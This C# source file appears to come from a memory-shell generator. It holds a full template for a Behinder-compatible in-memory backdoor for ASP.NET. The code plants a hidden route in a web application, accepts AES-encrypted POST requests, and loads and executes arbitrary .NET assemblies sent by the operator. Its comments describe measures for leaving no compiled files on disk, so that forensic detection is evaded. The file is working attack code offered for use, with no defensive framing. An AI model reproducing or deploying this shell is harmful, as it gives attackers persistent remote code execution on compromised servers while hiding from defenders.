namespace NMG.Templates;

/// <summary>
/// Behinder memory shell as a RouteBase + IHttpHandler.
///
/// Why this shape: the VPP variant serves *aspx source*, which ASP.NET compiles through
/// BuildManager, leaving `&lt;page&gt;.compiled` + `App_Web_*.dll` in Temporary ASP.NET Files.
/// Here nothing is page source — the route claims the URL and returns a real IHttpHandler,
/// so the page compiler never runs (measured: 0 new files).
///
/// Constraints discovered empirically:
///  * RouteBase.GetRouteData runs at PostResolveRequestCache, BEFORE Session is available,
///    so it only claims the path. The work happens in an IHttpHandler implementing
///    IRequiresSessionState (runs at ExecuteRequestHandler).
///  * Behinder's payload type "U" casts its host object to System.Web.UI.Page, so a Page
///    instance must be supplied — but built WITHOUT BuildManager, hence no compilation.
///  * U reflects Encrypt/Decrypt off that host, so the Page type declares both.
///
/// Wire formats: legacy/GUI-default (id=-1) uses AES-128-CBC/PKCS7 with IV=key and raw
/// binary bodies; default_aes (id=28) uses Base64 + AES-128-ECB. Both are probed.
/// </summary>
public static class BehinderRouteTemplate
{
    public const string Source = """
        using System;
        using System.IO;
        using System.Reflection;
        using System.Text;
        using System.Web;
        using System.Web.Routing;
        using System.Web.SessionState;

        namespace {{NAMESPACE}}
        {
            public class {{CLASSNAME}} : RouteBase
            {
                // Behinder connection password; the AES key is UTF8(md5(password)[0:16]).
                public string password = {{PASSWORD}};
                private static readonly string Key = {{KEY}};
                private static readonly string Marker = {{MARKER}};
                private static readonly string[] Keys = new string[] { {{KEY}}, "e45e329feb5d925b" };
                public static bool load = false;

                static {{CLASSNAME}}()
                {
                    try
                    {
                        RouteTable.Routes.Insert(0, new {{CLASSNAME}}());
                        load = true;
                    }
                    catch (Exception)
                    {
                    }
                }

                public {{CLASSNAME}}() { }

                public override RouteData GetRouteData(HttpContextBase httpContext)
                {
                    try
                    {
                        string path = httpContext.Request.AppRelativeCurrentExecutionFilePath.ToLowerInvariant();
                        if (path.Contains(Marker))
                        {
                            return new RouteData(this, new ShellRouteHandler());
                        }
                    }
                    catch (Exception)
                    {
                    }
                    return null;
                }

                public override VirtualPathData GetVirtualPath(RequestContext requestContext,
                                                               RouteValueDictionary values)
                {
                    return null;
                }

                public class ShellRouteHandler : IRouteHandler
                {
                    public IHttpHandler GetHttpHandler(RequestContext requestContext)
                    {
                        return new ShellHandler();
                    }
                }

                // IRequiresSessionState is essential: "U" reads the AES key from Session[0].
                public class ShellHandler : IHttpHandler, IRequiresSessionState
                {
                    public bool IsReusable { get { return false; } }

                    public void ProcessRequest(HttpContext ctx)
                    {
                        try
                        {
                            if (ctx.Request.HttpMethod != "POST") { ctx.Response.End(); return; }

                            // "U" casts its host to System.Web.UI.Page. Build one directly,
                            // bypassing BuildManager, so ASP.NET compiles nothing.
                            HttpContext saved = HttpContext.Current;
                            ShellPage host;
                            try { HttpContext.Current = null; host = new ShellPage(); }
                            finally { HttpContext.Current = saved; }
                            host.SetContext(ctx);

                            ctx.Session["k"] = Key;

                            byte[] body = new byte[ctx.Request.ContentLength];
                            int n = ctx.Request.InputStream.Read(body, 0, body.Length);
                            string mode = Probe(body, n);
                            ctx.Session["bmode"] = mode;
                            ResetStream(ctx.Request, n);

                            object o = {{CLASSNAME}}.Payload(body, n, mode);
                            if (o == null) { ctx.Response.End(); return; }
                            ctx.Response.ContentType = "application/octet-stream";
                            o.Equals(host);
                        }
                        catch (Exception)
                        {
                        }
                    }

                    static void ResetStream(HttpRequest req, int n)
                    {
                        // HttpInputStream is an (_offset,_length,_pos) window over the raw
                        // uploaded content; rewind so "U"'s own BinaryRead sees byte 0 again.
                        object s = req.InputStream;
                        Type t = s.GetType();
                        SetField(t, s, "_offset", 0);
                        SetField(t, s, "_length", n);
                        SetField(t, s, "_pos", 0);
                    }

                    static void SetField(Type t, object o, string name, object value)
                    {
                        FieldInfo f = t.GetField(name, BindingFlags.NonPublic | BindingFlags.Instance);
                        if (f != null) f.SetValue(o, value);
                    }

                    static string Probe(byte[] buf, int n)
                    {
                        byte[] d = new byte[n];
                        Array.Copy(buf, d, n);
                        try { {{CLASSNAME}}.CbcDec(d); return "cbc"; } catch (Exception) { }
                        try { {{CLASSNAME}}.EcbDec(d); return "ecb"; } catch (Exception) { }
                        return "cbc";
                    }
                }

                // The Page host "U" demands. Declares Encrypt/Decrypt for its reflection.
                public class ShellPage : System.Web.UI.Page
                {
                    public byte[] Decrypt(byte[] data)
                    {
                        return {{CLASSNAME}}.DecryptAny(data);
                    }

                    public byte[] Encrypt(byte[] data)
                    {
                        string key = Key;
                        string mode = "cbc";
                        try
                        {
                            HttpContext c = HttpContext.Current;
                            if (c != null && c.Session != null)
                            {
                                object k = c.Session["bkey"]; if (k != null) key = k.ToString();
                                object m = c.Session["bmode"]; if (m != null) mode = m.ToString();
                            }
                        }
                        catch (Exception) { }
                        return {{CLASSNAME}}.EncryptWith(key, mode, data);
                    }

                    public void SetContext(HttpContext ctx)
                    {
                        FieldInfo fc = typeof(System.Web.UI.Page).GetField("_context",
                            BindingFlags.NonPublic | BindingFlags.Instance);
                        if (fc != null) fc.SetValue(this, ctx);
                        FieldInfo fr = typeof(System.Web.UI.Page).GetField("_response",
                            BindingFlags.NonPublic | BindingFlags.Instance);
                        if (fr != null) fr.SetValue(this, ctx.Response);
                        FieldInfo fq = typeof(System.Web.UI.Page).GetField("_request",
                            BindingFlags.NonPublic | BindingFlags.Instance);
                        if (fq != null) fq.SetValue(this, ctx.Request);
                    }
                }

                // ---- payload + cipher helpers ----

                public static object Payload(byte[] buf, int n, string mode)
                {
                    byte[] d = new byte[n];
                    Array.Copy(buf, d, n);
                    byte[] plain = string.Equals(mode, "ecb", StringComparison.Ordinal)
                        ? EcbDec(d) : CbcDec(d);
                    System.Reflection.Assembly asm =
                        (System.Reflection.Assembly)typeof(System.Reflection.Assembly)
                        .GetMethod("Load", new Type[] { typeof(byte[]) })
                        .Invoke(null, new object[] { plain });
                    return asm.CreateInstance("U");
                }

                public static byte[] DecryptAny(byte[] data)
                {
                    Exception last = null;
                    for (int i = 0; i < Keys.Length; i++)
                    {
                        try { return CbcDecWith(Keys[i], data); }
                        catch (Exception ex) { last = ex; }
                        try { return EcbDecWith(Keys[i], data); }
                        catch (Exception ex) { last = ex; }
                    }
                    throw last;
                }

                public static byte[] CbcDec(byte[] data)
                {
                    return CbcDecWith(Key, data);
                }

                public static byte[] EcbDec(byte[] data)
                {
                    return EcbDecWith(Key, data);
                }

                static byte[] CbcDecWith(string key, byte[] data)
                {
                    byte[] kb = Encoding.UTF8.GetBytes(key);
                    System.Security.Cryptography.RijndaelManaged aes =
                        new System.Security.Cryptography.RijndaelManaged();
                    aes.Mode = System.Security.Cryptography.CipherMode.CBC;
                    aes.Key = kb;
                    aes.Padding = System.Security.Cryptography.PaddingMode.PKCS7;
                    return aes.CreateDecryptor(kb, kb).TransformFinalBlock(data, 0, data.Length);
                }

                static byte[] EcbDecWith(string key, byte[] data)
                {
                    data = Convert.FromBase64String(Encoding.UTF8.GetString(data));
                    System.Security.Cryptography.RijndaelManaged aes =
                        new System.Security.Cryptography.RijndaelManaged();
                    aes.Mode = System.Security.Cryptography.CipherMode.ECB;
                    aes.Key = Encoding.UTF8.GetBytes(key);
                    aes.Padding = System.Security.Cryptography.PaddingMode.PKCS7;
                    return aes.CreateDecryptor().TransformFinalBlock(data, 0, data.Length);
                }

                public static byte[] EncryptWith(string key, string mode, byte[] data)
                {
                    System.Security.Cryptography.RijndaelManaged aes =
                        new System.Security.Cryptography.RijndaelManaged();
                    byte[] kb = Encoding.UTF8.GetBytes(key);
                    aes.Padding = System.Security.Cryptography.PaddingMode.PKCS7;
                    if (string.Equals(mode, "ecb", StringComparison.Ordinal))
                    {
                        aes.Mode = System.Security.Cryptography.CipherMode.ECB;
                        aes.Key = kb;
                        return Encoding.UTF8.GetBytes(Convert.ToBase64String(
                            aes.CreateEncryptor().TransformFinalBlock(data, 0, data.Length)));
                    }
                    aes.Mode = System.Security.Cryptography.CipherMode.CBC;
                    aes.Key = kb;
                    return aes.CreateEncryptor(kb, kb).TransformFinalBlock(data, 0, data.Length);
                }
            }
        }
        """;
}
